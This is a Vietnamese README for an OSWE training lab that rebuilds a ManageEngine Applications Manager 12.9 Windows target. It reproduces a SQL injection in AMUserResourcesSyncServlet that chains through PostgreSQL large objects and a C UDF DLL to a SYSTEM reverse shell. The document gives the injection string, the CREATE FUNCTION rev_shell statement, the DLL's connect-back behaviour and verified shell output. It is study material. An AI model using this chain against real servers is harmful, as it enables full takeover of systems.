# ManageEngine Applications Manager 12.9 (build 12900) — Windows lab (Chương 4 OSWE/WEB-300)

Lab Windows dựng theo đúng target của bài: **Windows Server 2012 R2** + installer
Windows `.exe` gốc của ManageEngine, cuối chuỗi là PostgreSQL large object →
**DLL UDF 32-bit** → `cmd.exe` dưới tài khoản service. Đây không phải bản mô
phỏng bằng servlet hay database tự viết.

> Trong khóa học, bài ManageEngine dùng bộ tool
> `me_udf_rev_shell_completed.py` + `rev_shell_completed.c`: tạo large object,
> ghi DLL, `lo_export`, `CREATE FUNCTION`, rồi `SELECT rev_shell(...)` để lấy
> Shell. Lab Windows tái hiện đúng bước đó trên bản `.exe` thật.
>
> Nếu bạn muốn bản Docker/CentOS 7, xem [`../linux/README.md`](../linux/README.md).

## 1. Trạng thái lab hiện tại

| Thành phần | Giá trị |
|---|---|
| Hypervisor | VMware Workstation, VM headless |
| VM | `_lab-assets\ManageEngine\windows\vm\ManageEngine-Win2012R2\ManageEngine-Win2012R2.vmx` (4 GB RAM, 2 vCPU, UEFI, ổ SATA 60 GB) |
| Guest | `MANAGEENGINE`, Windows Server 2012 R2 Standard Evaluation x64, build 9600 |
| Guest IP | `192.168.217.133` (VMnet8 NAT, MAC `00:50:56:2A:00:12`) |
| ManageEngine | Applications Manager **12.9 build 12900**, installer `.exe` 32-bit |
| App path | `C:\Program Files (x86)\ManageEngine\AppManager12` |
| Windows service | `Applications Manager`, `LocalSystem`, `AUTO_START` |
| Web | `https://192.168.217.133:8443/` — `admin` / `admin`; HTTP `http://192.168.217.133:9090/` |
| Database | PostgreSQL **9.2.4 32-bit x86** (bundled), db `amdb`, `postgres` / `appmanager`, chỉ listen `127.0.0.1:15432` trong guest |
| Windows login | `MANAGEENGINE\Administrator` / `LabPass123!`; RDP 3389 |
| WinRM | `http://192.168.217.133:5985/wsman`, NTLM |
| Windows license | Bản Evaluation đã `slmgr /rearm` + reboot; trạng thái `Licensed`, còn 180 ngày tính từ 2027-01-01 |
| ManageEngine license | Chọn 30 Day Trial khi cài; trial 2016 đã hết hạn nên tự chuyển **Free/OEM Edition** (dashboard hiện “Applications Manager OEM Edition”) |

Kiểm tra nhanh từ host:

```powershell
cd C:\Users\chivi\Desktop\OSWE-Labs-Poc
.\ManageEngine\windows\lab_run.ps1 status
```

IP guest lấy theo DHCP của VMnet8; `lab_run.ps1 ip` in IP hiện tại.

## 2. Cấu trúc thư mục

```text
ManageEngine/
├── README.md                  # chọn bản Windows hay Linux
├── windows/
│   ├── README.md              # file này
│   ├── lab_run.ps1            # wrapper PowerShell
│   ├── lab_ctl.py             # vmrun + WinRM NTLM: status/start/stop/restart/rdp/logs/poc
│   ├── import-ova.ps1         # tải/import OVA cho người clone repo
│   ├── ova-manifest.json      # SHA-256 + Google Drive id của OVA
│   ├── Autounattend.xml       # cài Windows Server 2012 R2 không tương tác
│   ├── FirstLogon.cmd         # bật WinRM/RDP, tắt firewall lab
│   ├── make_autounattend_iso.py
│   ├── Install.iss            # response file do wizard tự ghi
│   ├── installer.sha256
│   ├── windows-server-2012r2.iso.sha256
│   ├── fetch_installer.ps1    # tải installer .exe gốc + kiểm SHA-256
│   ├── fetch_windows_iso.ps1  # tải ISO Evaluation chính thức
│   ├── seed.sql               # 4 training rows cho AM_USERRESOURCESTABLE
│   ├── guest/
│   │   └── firststart.ps1     # driver trả lời EULA/menu lần chạy đầu
│   ├── poc/
│   │   ├── me_windows_rev_shell.py
│   │   └── payload/
│   │       ├── rev_shell.c
│   │       └── rev_shell.dll
│   └── requirements.txt
└── linux/                     # bản Linux thay thế (Docker), xem linux/README.md
```

Các asset lớn (`_lab-assets/`, đã ignore) gồm VM đang chạy, OVA, ISO Windows và
build tree PostgreSQL đã gom từ máy dựng bản đầu. Không nằm trong Git:

- VM disk/OVA/ISO/build tree dưới `_lab-assets/ManageEngine/windows/`.
- Installer proprietary:
  `ManageEngine\windows\vendor\ManageEngine_ApplicationsManager.exe`
  (`.gitignore` đã loại cả `linux/vendor/` và `windows/vendor/`).
- Các file build tạm `.obj/.lib/.exp`.

Các bước dựng VM/cài đặt được ghi lại trong phần 6; file
`lab_ctl.py`/`lab_run.ps1` hiện quản lý **VM đã cài sẵn** này.

## 3. Bắt đầu nhanh

Yêu cầu trên host: VMware Workstation (có `vmrun.exe`), Python venv của repo với
các package trong `ManageEngine/windows/requirements.txt`, và WinRM NTLM tới VM.

```powershell
cd C:\Users\chivi\Desktop\OSWE-Labs-Poc
.\venv\Scripts\python.exe -m pip install -r .\ManageEngine\windows\requirements.txt
```

```powershell
.\ManageEngine\windows\lab_run.ps1 status
.\ManageEngine\windows\lab_run.ps1 start      # nếu VM đang tắt
.\ManageEngine\windows\lab_run.ps1 import     # clone mới: tải/import OVA rồi start
.\ManageEngine\windows\lab_run.ps1 restart    # shutdown guest rồi bật lại
.\ManageEngine\windows\lab_run.ps1 stop
.\ManageEngine\windows\lab_run.ps1 ip
.\ManageEngine\windows\lab_run.ps1 logs --lines 40
.\ManageEngine\windows\lab_run.ps1 rdp        # mở mstsc tới guest
```

Controller dùng `vmrun` và WinRM/NTLM, không cần tài khoản admin trên host.
`start` sẽ đợi guest boot, WinRM, Windows Service và các cổng web sẵn sàng.

### Người clone repo lần đầu: dùng OVA có sẵn

Repo không chứa VM/OVA/ISO. Bản cài sẵn Windows Server 2012 R2 + ManageEngine
12.9 + PostgreSQL + seed được chia sẻ trên Google Drive (Viewer, anyone with the
link):

- Folder: [OSWE-Labs-Poc-ManageEngine-Windows](https://drive.google.com/drive/folders/1Iy1wIXTdaAk3wSid09stzyrNFARygPPV?usp=sharing)
- OVA: `ManageEngine-Win2012R2.ova` — 4,881,645,568 bytes — SHA-256
  `B06503089254900F2567F3B6646A16D3560995622466C379EE9B08616B6C853A`
- File: [ManageEngine-Win2012R2.ova](https://drive.google.com/file/d/1Gpt5ITWeCvloYjSrfAJGICwgB-BEkaHf/view?usp=sharing)
- Cùng folder còn có `ManageEngine-Win2012R2.ova.sha256`.

Sau khi clone repo và cài các package trong `requirements.txt`:

```powershell
.\ManageEngine\windows\lab_run.ps1 import
```

Script `import-ova.ps1`:

1. Nếu chưa có OVA trong `_lab-assets\ManageEngine\windows\ova\`, tải từ file
   ID trong `ova-manifest.json` bằng `gdown`.
2. Kiểm tra kích thước và SHA-256 với manifest.
3. Import bằng `ovftool` vào
   `_lab-assets\ManageEngine\windows\vm\ManageEngine-Win2012R2\`.
4. Gán MAC tĩnh `00:50:56:2A:00:12`, NAT; OVA không còn CD-ROM/VNC.
5. Start VM, chờ WinRM + Windows Service + UI.

Không cần tải ISO Windows hay installer ManageEngine cho đường OVA. Máy clone
vẫn cần VMware Workstation, Internet để tải OVA, và file/folder Drive phải còn
share ở chế độ trên. Các flag hữu ích:

```powershell
.\ManageEngine\windows\import-ova.ps1 -OvaPath 'D:\path\ManageEngine-Win2012R2.ova'
.\ManageEngine\windows\import-ova.ps1 -NoStart
.\ManageEngine\windows\import-ova.ps1 -Force   # xóa VM đã import trong assets rồi import lại
```

OVA chứa Windows Server 2012 R2 Evaluation và ManageEngine proprietary đã cài;
chỉ chia sẻ trong phạm vi được phép. Nếu link Drive bị giới hạn quota/truy cập,
dùng `-OvaPath` với bản OVA local hoặc dựng lại theo phần 6.

### Truy cập UI

- Cách giống bài: `lab_run.ps1 rdp`, đăng nhập
  `MANAGEENGINE\Administrator` / `LabPass123!`, rồi mở
  `https://localhost:8443/` bằng trình duyệt trong guest.
- Từ host có thể mở `https://192.168.217.133:8443/`; nếu trình duyệt từ chối
  certificate thì đó là cert gốc RSA-1024/MD5 cũ của bản 2016. Mình **không sửa
  certificate trên Windows** để giữ target gốc. Python/requests với
  `verify=False` vẫn kết nối được và đây là cách các PoC trong bài chạy.
- WinRM dùng NTLM (`pywinrm`), không dùng Basic.

### Database

```powershell
# Chạy bên trong guest (RDP) hoặc qua WinRM; DB chỉ listen loopback trong guest
$env:PGPASSWORD = 'appmanager'
& 'C:\Program Files (x86)\ManageEngine\AppManager12\working\pgsql\bin\psql.exe' `
  -h 127.0.0.1 -p 15432 -U postgres -d amdb
```

```sql
select userid, resourceid from am_userresourcestable order by 1, 2;
-- 1 | 101
-- 1 | 102
-- 2 | 201
-- 2 | 202
```

## 4. Tái hiện RCE Windows của bài

Trước khi exploit, endpoint bình thường trả 2 dòng:

```text
GET /servlet/AMUserResourcesSyncServlet?ForMasRange=1&userId=1
-> 101\r\n102\r\n
```

Stacks query `userId=1;SELECT pg_sleep(2);--` trả HTTP 200 sau khoảng 2 giây.
Dấu `'` trong input bị servlet HTML-encode; payload dùng `$$...$$` để không cần
dấu nháy đơn. Đây là đúng hành vi và đúng servlet của bản gốc.

### Chạy PoC hoàn chỉnh

```powershell
.\ManageEngine\windows\lab_run.ps1 poc
```

hoặc gọi trực tiếp:

```powershell
.\venv\Scripts\python.exe .\ManageEngine\windows\poc\me_windows_rev_shell.py `
  --target https://192.168.217.133:8443
```

Script sẽ:

1. Bind listener TCP `0.0.0.0:4444` (attacker IP tự chọn theo route tới target).
2. Qua SQLi gọi `lo_unlink(1337)` rồi `lo_import('C:\windows\win.ini', 1337)` để
   tạo metadata cho large object.
3. Ghi 42 page (mỗi page 2048 byte = 4096 ký tự hex) chứa
   `rev_shell.dll` vào `PG_LARGEOBJECT`.
4. `lo_export` DLL tới `C:\Users\Public\rev_shell.dll`.
5. Tạo UDF:

```sql
CREATE OR REPLACE FUNCTION rev_shell(text, integer) RETURNS void
AS $$C:\Users\Public\rev_shell.dll$$,$$connect_back$$ LANGUAGE C STRICT
```

6. Gọi `SELECT rev_shell($$<host-ip>$$, 4444)`; DLL gọi `WSAConnect` rồi
   `CreateProcess("cmd.exe")` với stdin/stdout/stderr gắn vào socket.
7. Gửi vài lệnh kiểm chứng qua shell và in ra màn hình.

Kết quả đã kiểm chứng trên lab này:

```text
whoami
nt authority\system

hostname
MANAGEENGINE

ver
Microsoft Windows [Version 6.3.9600]

echo OSWE_WINDOWS_RCE_OK
OSWE_WINDOWS_RCE_OK

dir C:\Users\Public\rev_shell.dll
85,504 rev_shell.dll
```

Shell chạy với cwd của PostgreSQL:
`C:\Program Files (x86)\ManageEngine\AppManager12\working\pgsql\data\amdb`.
PostgreSQL, Java và wrapper của ManageEngine đều chạy dưới
**NT AUTHORITY\SYSTEM**; đây là lý do `whoami` trả SYSTEM, tương đương Windows
service account của bài.

### Payload DLL

`poc/payload/rev_shell.c` là UDF `connect_back(text, integer)`. DLL đã build sẵn:

| Thuộc tính | Giá trị |
|---|---|
| File | `poc/payload/rev_shell.dll` |
| Kiến trúc | PE32 x86 (`machine 0x014C`), 85.504 byte |
| Export | `Pg_magic_func`, `connect_back`, `pg_finfo_connect_back` |
| Compile | MSVC x86, CRT tĩnh `/MT`, header PostgreSQL 9.2.4 x86 |
| Import lib | `working\pgsql\lib\postgres.lib` và `postgresql-9.2.4-1-windows-binaries.zip` có hash trùng nhau |
| SHA-256 hiện tại | `44C4A571EA3773FD0E438F2F379EE16E18254B4202D56C0ACB6048CB7D6796C8` |

Nếu chạy lại nhiều lần: khi DLL đang được một backend PostgreSQL load thì
Windows khóa file, nên `lo_export` lần sau có thể thất bại. `lab_run.ps1 restart`
sẽ dừng/mở VM và làm PostgreSQL nhả DLL; sau đó chạy lại PoC. Lab đã chạy lại
PoC thành công sau khi restart ManageEngine.

## 5. Lệnh quản lý lab

| Lệnh | Tác dụng |
|---|---|
| `.\ManageEngine\windows\lab_run.ps1 status` | Trạng thái VM, IP, WinRM, service, cổng, UI |
| `.\ManageEngine\windows\lab_run.ps1 import [args]` | Tải OVA từ Drive (nếu chưa có), verify SHA-256, import và start |
| `.\ManageEngine\windows\lab_run.ps1 start` | Bật VM nếu cần, đợi WinRM, bật service nếu cần, đợi UI |
| `.\ManageEngine\windows\lab_run.ps1 stop` | Gọi ManageEngine shutdown rồi `shutdown /s` guest |
| `.\ManageEngine\windows\lab_run.ps1 restart [--force]` | Dừng rồi bật lại; `--force` chỉ dùng khi không shutdown được |
| `.\ManageEngine\windows\lab_run.ps1 rdp` | Mở `mstsc.exe /v:<IP>` |
| `.\ManageEngine\windows\lab_run.ps1 logs --lines N` | Tail `working\logs\wrapper.log` của service |
| `.\ManageEngine\windows\lab_run.ps1 poc [args]` | Chạy PoC Windows; các arg thêm được chuyển cho PoC |
| `.\ManageEngine\windows\lab_run.ps1 ip` | In IP guest |

Controller mặc định trỏ tới
`_lab-assets\ManageEngine\windows\vm\ManageEngine-Win2012R2\ManageEngine-Win2012R2.vmx`
và `C:\Program Files (x86)\VMware\VMware Workstation\vmrun.exe`. Đổi các hằng
`DEFAULT_VMX` / `DEFAULT_VMRUN` trong `lab_ctl.py` nếu đặt VM hoặc VMware ở chỗ
khác.

## 6. Đã dựng lab này như thế nào

Phần này ghi lại quy trình đã dùng để tạo VM/Windows/ManageEngine; dùng khi
nghiên cứu lại hoặc dựng VM mới. Nó không bắt đầu từ VM trắng mỗi lần chạy
`lab_run.ps1`.

### 6.1 Asset gốc

**Installer Windows 12.9 build 12900**

```text
File:    ManageEngine_ApplicationsManager.exe (32-bit InstallScript Launcher)
Size:    83,543,144 bytes
SHA-256: 806635779E5C05B275FC6201968E7E24C522DE24F2123AD5AED4D8AC8C347A39
Source:  Wayback 20231108135332
         https://web.archive.org/web/20231108135332id_/https://archives.manageengine.com/applications_manager/12900/ManageEngine_ApplicationsManager.exe
Signer:  ZOHO Corporation (Authenticode Valid)
```

`fetch_installer.ps1` tải lại, kiểm tra kích thước/SHA-256 và hỗ trợ `-Proxy`
(ví dụ `-Proxy socks5h://127.0.0.1:40000`).

**Windows Server 2012 R2 Evaluation**

```text
File:    Windows_Server_2012_R2_EVAL_EN-US.ISO
Size:    4,542,291,968 bytes
SHA-256: 6612B5B1F53E845AACDF96E974BB119A3D9B4DCB5B82E65804AB7E534DC7B4D5
Source:  Microsoft Evaluation Center (fwlink LinkID=2195443)
         https://download.microsoft.com/download/6/2/A/62A76ABB-9990-4EFC-A4FE-C7D698DAEB96/9600.17050.WINBLUE_REFRESH.140317-1640_X64FRE_SERVER_EVAL_EN-US-IR3_SSS_X64FREE_EN-US_DV9.ISO
```

Image dùng để cài là index/name
`Windows Server 2012 R2 SERVERSTANDARD` (Server with a GUI), không phải bản
Core.

### 6.2 VM VMware

VM canonical hiện nằm trong `_lab-assets\ManageEngine\windows\vm\ManageEngine-Win2012R2`
(được import từ OVA); VM/ISO/build gốc đã gom vào `_lab-assets` và bản VM trùng
lặp cũ đã xóa:

- 4 GB RAM, 2 vCPU, UEFI, Secure Boot tắt.
- Disk `ManageEngine-Win2012R2-sata.vmdk` 60 GB growable. **Phải dùng SATA AHCI**
  (`sata0.virtualDev = "ahci"`, disk ở `sata0:2`, VMDK tạo với
  `vmware-vdiskmanager -a ide`). WinPE của bản 2012 R2 trong lần dựng này không
  nhận disk LSI Logic Parallel/`lsisas1068`; `diskpart list disk` trống.
- CD-ROM SATA 0: ISO Windows; CD-ROM SATA 1: ISO `oswe-autounattend.iso`.
- NIC e1000, NAT VMnet8, MAC tĩnh `00:50:56:2A:00:12`.
- VNC được dùng trong quá trình cài ban đầu nhưng đã bị gỡ khỏi VMX trước khi
  export OVA (OVA không mở cổng VNC).

Windows Setup có prompt “Press any key to boot from CD or DVD” và timeout sau
vài giây; khi cài mới cần gửi một phím qua VMware console/VNC. Sau khi Windows
đã cài, không cần thao tác này nữa vì boot từ ổ đĩa.

`make_autounattend_iso.py` tạo ISO nhỏ chứa `Autounattend.xml` + `FirstLogon.cmd`
(dùng `pycdlib`). `Autounattend.xml` tạo layout GPT UEFI (ESP 260 MB, MSR 16 MB,
Windows), chọn image `SERVERSTANDARD`, đặt Administrator password
`LabPass123!`, AutoLogon một lần, rồi `FirstLogon.cmd` bật WinRM/RDP và tắt
firewall trong guest. VM hiện tại đã chạy qua bước này nên WinRM/RDP đã mở.

### 6.3 Cài ManageEngine bằng installer `.exe`

Installer được chạy trong guest bằng Administrator. Wizard đã ghi response file
`Install.iss` vào `C:\Users\Administrator\Downloads\Install.iss`; bản trong repo
`ManageEngine\windows\Install.iss` là file gốc đó (2158 byte).

Các lựa chọn chính của lần cài:

| Bước | Lựa chọn |
|---|---|
| Edition | Professional Edition |
| Trial/Registered | 30 Day Trial |
| Database | PostgreSQL bundled |
| Destination | `C:\Program Files (x86)\ManageEngine\AppManager12` |
| Web port / SSL port | `9090` / `8443` |
| Registration | Skip (không gửi thông tin cá nhân) |
| Finish | Bỏ “Launch Applications Manager now” |

Service được InstallShield đăng ký:

```text
Name:        Applications Manager
Binary:      working\wrapper.exe -s working\conf\wrapper.conf
Account:     LocalSystem
Start type:  AUTO_START
```

Response file có thể dùng lại với cú pháp silent installation của hãng:

```text
ManageEngine_ApplicationsManager.exe -s -a -s -f1"Install.iss" -f2"Install.log"
```

(`Install.iss` được record từ lần cài wizard thành công này; nếu một VM mới
không nhận silent mode, chạy lại wizard và chọn như bảng trên.)

### 6.4 License/EULA lần chạy đầu

Đây là điểm quan trọng nhất khi tự dựng lab Windows:

1. Service `Applications Manager` chạy không có stdin. Nếu bật service ngay sau
   khi cài, JVM sẽ in `Do you accept the LICENSE AGREEMENT (y/n)` rồi treo mãi
   (trong `logs\wrapper.log`).
2. Copy license Free có sẵn trong sản phẩm:
   `working\classes\FreeLicense.xml` → `working\classes\Free.xml` (và xóa
   `AdventNetLicense.xml` nếu chưa có trạng thái chạy lần đầu).
3. Chạy wrapper ở chế độ console trong một scheduled task/console, dùng
   `working\wrapper.exe -c conf\wrapper.conf` và trả lời đúng từng prompt. File
   `guest\firststart.ps1` làm việc này: thấy
   `Do you accept the LICENSE AGREEMENT` → gửi `y`; thấy menu “REGISTRATION”
   → gửi `f` để chọn Free mode. Trong lần chạy đầu nó ghi
   `C:\oswe\me-firststart.log`.
4. Khi Java chạy xong, sản phẩm tạo `working\classes\AdventNetLicense.xml`
   (hash trùng `FreeLicense.xml`). License/eula state được lưu lại.
5. Dừng instance console bằng `shutdownApplicationsManager.bat`; bỏ scheduled
   task first-run. Từ đó bật bằng **Windows service** bình thường: service
   không hỏi EULA nữa và khởi động lại sau reboot/mỗi lần `lab_run.ps1 start`.

Trong lần dựng này license state đã được lưu xong; service hiện chạy bình thường.
Không xóa `AdventNetLicense.xml`/`FreeLicense.xml` trong guest.

### 6.5 Seed dữ liệu lab

Sau khi sản phẩm tạo schema, bảng `am_userresourcestable` trống. Chạy
`seed.sql` (nội dung giống lab Linux) để endpoint bình thường trả
`101\r\n102\r\n` như target trong bài:

```sql
INSERT INTO am_userresourcestable (userid, resourceid) ...
```

Đây chỉ là dữ liệu test cho bảng có sẵn; schema, class/servlet và UDF
loader đều từ ManageEngine gốc.

### 6.6 Ghi chú Windows/license

- Ảnh Evaluation cài ngày 2027 ban đầu báo hết grace (`Notification`,
  `0xC004F009`) vì thời gian hiện tại đã quá hạn 180 ngày của media 2014. Đã
  chạy `slmgr /rearm`, reboot; hiện `License Status: Licensed`, còn 180 ngày
  tính từ 2027-01-01. Nếu lab dùng lâu dài, cần rearm lại/reinstall Windows
  trong 180 ngày.
- ManageEngine 2016 trial 30 ngày không thể kích hoạt hợp lệ trong môi trường
  2027; sản phẩm tự chuyển Free/OEM mode. JAR, servlet, SQLi, PostgreSQL và UDF
  chain không đổi. UI có thể hiện “OEM Edition” và giới hạn monitor/user của
  bản Free.
- TLS: giữ cert gốc của installer Windows (RSA-1024/MD5) thay vì thay bằng cert
  mới như lab Linux. Vì vậy host browser/curl hiện đại có thể từ chối; PoC dùng
  Python/OpenSSL `verify=False` và đã kiểm chứng.

## 7. Windows khác Linux thế nào

| | `windows/` (bản giống bài) | `linux/` (bản Docker thay thế) |
|---|---|---|
| Target OS | Windows Server 2012 R2 trong VMware VM | CentOS 7 trong Docker (Linux) |
| Installer | `ManageEngine_ApplicationsManager.exe` 32-bit | `ManageEngine_ApplicationsManager_64bit.bin` |
| App path | `C:\Program Files (x86)\ManageEngine\AppManager12` | `/opt/ME/AppManager12` |
| Database | PostgreSQL 9.2.4 32-bit x86 bundled, loopback `15432` trong guest | PostgreSQL 9.2.4 bundled trong container |
| UDF cuối | `rev_shell.dll` PE32 + `connect_back` | `pg_exec.so` ELF |
| Shell account | **NT AUTHORITY\SYSTEM** (service LocalSystem) | user OS `postgres` (UID 1000) |
| UI | `https://192.168.217.133:8443/` | `https://127.0.0.1:8443/` |
| Start/stop | `windows\lab_run.ps1` (VMware + WinRM) | `linux\lab_run.ps1` / `.sh` (Docker Compose) |

Cả hai bản dùng đúng installer gốc 12.9 build 12900; không bản nào là servlet
tự viết. Bản Windows mới là bản khớp trực tiếp với Windows target và bước
reverse-shell bằng DLL trong bài.

## 8. Giới hạn và an toàn

- Lab chỉ chạy trong mạng NAT local. Guest Windows có firewall tắt, RDP/WinRM
  mở bằng mật khẩu lab; không expose các cổng này ra Internet. Console VMware
  trên host vẫn dùng được nếu mở GUI; OVA không kèm dịch vụ VNC.
- Các credential (`Administrator/LabPass123!`, `admin/admin`,
  `postgres/appmanager`) là lab, không dùng lại ở nơi khác.
- JRE 7/Java cũ, PostgreSQL 9.2.4, ManageEngine 2016 và Windows Server 2012 R2
  đều EOL; đây là mục tiêu luyện khai thác, không phải cấu hình production.
- Installer ManageEngine là proprietary và không nằm trong Git; chạy script
  fetch (hoặc dùng bản đã có trên máy) trước khi cài lại trong VM mới.
- Windows VM disk, OVA, ISO và build tree nằm trong `_lab-assets/` và không nằm
  trong Git. Người clone repo dùng OVA từ Google Drive (xem phần bắt đầu nhanh).

## 9. Nguồn tham khảo

- [Notion — Chương 4: ManageEngine AMUserResourcesSyncServlet SQL Injection RCE](https://app.notion.com/p/442e29bef78c81c39f30e52e913133ae)
- [OffSec WEB-300 2022 — ManageEngine Applications Manager](https://www.offsec.com/documentation/awae-syllabus.pdf)
- [timip/OSWE — danh sách link tham khảo](https://github.com/timip/OSWE)
- [Silent installation of Applications Manager on Windows](https://pitstop.manageengine.com/portal/en/kb/articles/how-to-perform-silent-installation-of-applications-manager-in-windows)
- [Wayback snapshot installer Windows 12.9 build 12900](https://web.archive.org/web/20231108135332id_/https://archives.manageengine.com/applications_manager/12900/ManageEngine_ApplicationsManager.exe)
- [Microsoft Evaluation Center — Windows Server 2012 R2](https://www.microsoft.com/en-us/evalcenter/evaluate-windows-server-2012-r2)
